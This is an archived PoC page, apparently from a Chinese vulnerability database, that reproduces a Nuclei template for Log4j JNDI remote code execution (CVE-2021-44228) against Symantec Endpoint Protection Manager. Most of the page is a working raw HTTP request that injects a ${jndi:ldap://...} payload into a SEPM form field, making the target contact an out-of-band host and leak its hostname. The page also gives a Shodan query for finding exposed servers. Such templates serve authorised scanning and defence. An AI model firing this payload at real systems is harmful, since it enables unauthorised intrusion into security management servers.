---
title: 'symantec-sepm-log4j-rce: Symantec SEPM - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: symantec
product: Symantec SEPM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/symantec-sepm-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/og3n3IpvzxbDIP679aOr_WkBgpF8poQzoVJheXfLInvdE3z8NCW1QI-5ugg51MyYB_y-ZHnK3_O2knUUq-nuWAITPxHNrRcKxfTkLlMmseiv64fDxQFMMX3tIbPiag
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/symantec-sepm-log4j-rce.yaml
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/security-advisories/Symantec-Security-Advisory-for-Log4j-2-CVE-2021-44228-Vulnerability/SYMSA19793
- https://knowledge.broadcom.com/external/article/230359
- https://community.broadcom.com/communities/community-home/digestviewer/view-question?ContributedContentKey=c2e5e1c9-982e-45b4-a5a4-29e014acfd73&CommunityKey=1ecf5f55-9545-44d6-b0f4-4e4a7f5f5e68
- https://s4e.io/tools/symantec-endpoint-protection-manager-remote-code-execution
- https://www.cybersecurity-help.cz/vdb/SB2021121312
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
---

# symantec-sepm-log4j-rce: Symantec SEPM - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/og3n3IpvzxbDIP679aOr_WkBgpF8poQzoVJheXfLInvdE3z8NCW1QI-5ugg51MyYB_y-ZHnK3_O2knUUq-nuWAITPxHNrRcKxfTkLlMmseiv64fDxQFMMX3tIbPiag) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Symantec SEPM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Symantec SPEM is susceptible to Log4j JNDI remote code execution.

## PoC

```yaml
id: symantec-sepm-log4j-rce

info:
  name: Symantec SEPM - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Symantec SPEM is susceptible to Log4j JNDI remote code execution.
  reference:
    - https://support.broadcom.com/security-advisory/content/security-advisories/Symantec-Security-Advisory-for-Log4j-2-CVE-2021-44228-Vulnerability/SYMSA19793
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:symantec:endpoint_protection_manager:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: title:"Symantec Endpoint Protection Manager"
    product: endpoint_protection_manager
    vendor: symantec
  tags: cve,cve2021,rce,jndi,log4j,symantec,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /console/apps/sepm HTTP/1.1
        Host: {{Hostname}}
        Cookie: cookieTest=true;
        Origin: {{RootURL}}
        Referer: {{RootURL}}/console/apps/sepm
        X-Requested-With: XMLHttpRequest
        Content-Type: application/x-www-form-urlencoded

        actionString=%2Fnoupdate%2FSEPMPasswordField_{{field}}%2F&storedActions%5B%5D=%2Ftype%2FSEPMPasswordField_{{field}}%2F${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}&__Action=v4&__FastSubmit=true

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output

    extractors:
      - type: kval
        kval:
          - interactsh_ip # Print remote interaction IP in output

      - type: regex
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print injection point in output
        part: interactsh_request

      - type: regex
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output
        part: interactsh_request
# digest: 4b0a00483046022100d9f8cf975467cbbca47ab7e2903e3be1c4c1096e2f964f7e131300758c156efa022100c335313f3c0043db47da9cfe7eaba24cc3f65b40b7e349c06183a74eb2206ce2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_symantec-sepm-log4j-rce-symantec-sepm-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_symantec-sepm-log4j-rce-symantec-sepm-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/symantec-sepm-log4j-rce.yaml
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/security-advisories/Symantec-Security-Advisory-for-Log4j-2-CVE-2021-44228-Vulnerability/SYMSA19793
- https://knowledge.broadcom.com/external/article/230359
- https://community.broadcom.com/communities/community-home/digestviewer/view-question?ContributedContentKey=c2e5e1c9-982e-45b4-a5a4-29e014acfd73&CommunityKey=1ecf5f55-9545-44d6-b0f4-4e4a7f5f5e68
- https://s4e.io/tools/symantec-endpoint-protection-manager-remote-code-execution
- https://www.cybersecurity-help.cz/vdb/SB2021121312
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
